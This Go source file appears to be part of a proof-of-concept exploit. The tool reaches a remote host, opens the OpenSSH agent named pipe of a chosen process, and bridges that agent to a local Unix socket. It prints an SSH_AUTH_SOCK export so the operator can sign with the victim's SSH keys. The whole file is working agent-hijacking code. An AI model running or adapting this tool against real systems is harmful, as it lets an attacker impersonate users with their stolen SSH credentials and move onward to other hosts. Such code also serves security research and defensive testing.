package main

import (
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"sync"
	"syscall"

	"golang.org/x/crypto/ssh"
	"golang.org/x/crypto/ssh/agent"
)

func agentUserName(keys []*agent.Key) string {
	names := map[string]string{}
	for _, key := range keys {
		if name := agentCommentUser(key.Comment); name != "" {
			names[strings.ToLower(name)] = displayIdentity(name)
		}
	}
	if len(names) == 1 {
		for _, name := range names {
			return name
		}
	}
	return unknownUser
}

func socketUserName(name string) string {
	name = strings.Map(func(r rune) rune {
		if r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || r == '-' || r == '_' {
			return r
		}
		return '_'
	}, name)
	if len(name) > 40 {
		name = name[:40]
	}
	if name == "" {
		return "Unkown_User"
	}
	return name
}

func listenAgentSocket(path, user string, pid uint32) (*net.UnixListener, string, func(), error) {
	directory := ""
	if path == "" {
		var err error
		directory, err = os.MkdirTemp("", "ssh-poc-")
		if err != nil {
			return nil, "", nil, err
		}
		path = filepath.Join(directory, fmt.Sprintf("%s-%d.sock", socketUserName(user), pid))
	}
	removeDirectory := func() {
		if directory != "" {
			_ = os.Remove(directory)
		}
	}
	absolute, err := filepath.Abs(path)
	if err != nil {
		removeDirectory()
		return nil, "", nil, err
	}
	listener, err := net.ListenUnix("unix", &net.UnixAddr{Name: absolute, Net: "unix"})
	if err != nil {
		removeDirectory()
		return nil, "", nil, err
	}
	listener.SetUnlinkOnClose(true)
	cleanup := func() { _ = listener.Close(); removeDirectory() }
	if err := os.Chmod(absolute, 0600); err != nil {
		cleanup()
		return nil, "", nil, err
	}
	return listener, absolute, cleanup, nil
}

// Keep ordinary identity/signature operations, including RSA signature flags
// and agent extensions, without allowing local clients to alter the agent.
type signingAgent struct{ agent.ExtendedAgent }

var errAgentMutation = errors.New("this bridge only exposes agent identities and signing")

func (signingAgent) Add(agent.AddedKey) error   { return errAgentMutation }
func (signingAgent) Remove(ssh.PublicKey) error { return errAgentMutation }
func (signingAgent) RemoveAll() error           { return errAgentMutation }
func (signingAgent) Lock([]byte) error          { return errAgentMutation }
func (signingAgent) Unlock([]byte) error        { return errAgentMutation }

func serveAgentBridge(ctx context.Context, listener *net.UnixListener, remote agent.Agent, debug bool) error {
	ctx, cancel := context.WithCancel(ctx)
	var mu sync.Mutex
	clients := map[net.Conn]bool{}
	var workers sync.WaitGroup
	stopped := make(chan struct{})
	go func() {
		defer close(stopped)
		<-ctx.Done()
		_ = listener.Close()
		mu.Lock()
		defer mu.Unlock()
		for conn := range clients {
			_ = conn.Close()
		}
	}()
	defer func() { cancel(); <-stopped; workers.Wait() }()
	for {
		conn, err := listener.AcceptUnix()
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return err
		}
		mu.Lock()
		if ctx.Err() != nil {
			mu.Unlock()
			_ = conn.Close()
			return nil
		}
		clients[conn] = true
		workers.Add(1)
		mu.Unlock()
		go func() {
			defer workers.Done()
			defer func() {
				_ = conn.Close()
				mu.Lock()
				delete(clients, conn)
				mu.Unlock()
			}()
			if err := agent.ServeAgent(remote, conn); debug && ctx.Err() == nil && err != nil && !errors.Is(err, io.EOF) && !errors.Is(err, net.ErrClosed) {
				errorf("[-] Local agent client disconnected: %v\n", err)
			}
		}()
	}
}

func exploitAgent(req request, debug bool, onReady func()) error {
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	printReview(req)
	progress := func(stage string) {
		if debug {
			printProgress(stage)
		}
	}
	res := result{Host: displayHost(req.Host), Auth: req.Auth, Pipe: pipeName}
	client, err := connectAgentSession(req, &res, progress)
	if err != nil {
		res.Error = err.Error()
		return errors.New(analysisFailure(res))
	}
	defer closeAgentSession(client)
	client.ProcessID = req.PID
	handle, err := openAgent(client)
	if err != nil {
		return fmt.Errorf("The OpenSSH agent named pipe could not be opened for PID %d: %w", req.PID, err)
	}
	defer client.CloseFile(handle)
	remote := agent.NewClient(&pipeStream{client: client, handle: handle})
	keys, err := remote.List()
	if err != nil {
		return fmt.Errorf("The agent identities for PID %d could not be read: %w", req.PID, err)
	}
	if len(keys) == 0 {
		return fmt.Errorf("PID %d has no agent identities", req.PID)
	}
	if ctx.Err() != nil {
		return nil
	}
	user := agentUserName(keys)
	listener, path, cleanup, err := listenAgentSocket(req.Socket, user, req.PID)
	if err != nil {
		return fmt.Errorf("The local Unix agent socket could not be created: %w", err)
	}
	defer cleanup()
	onReady()
	statusf("[+] SSH agent socket for %s via PID %d: %s\n", user, req.PID, path)
	fmt.Printf("export SSH_AUTH_SOCK=%s\n", shellQuote(path))
	return serveAgentBridge(ctx, listener, signingAgent{remote}, debug)
}
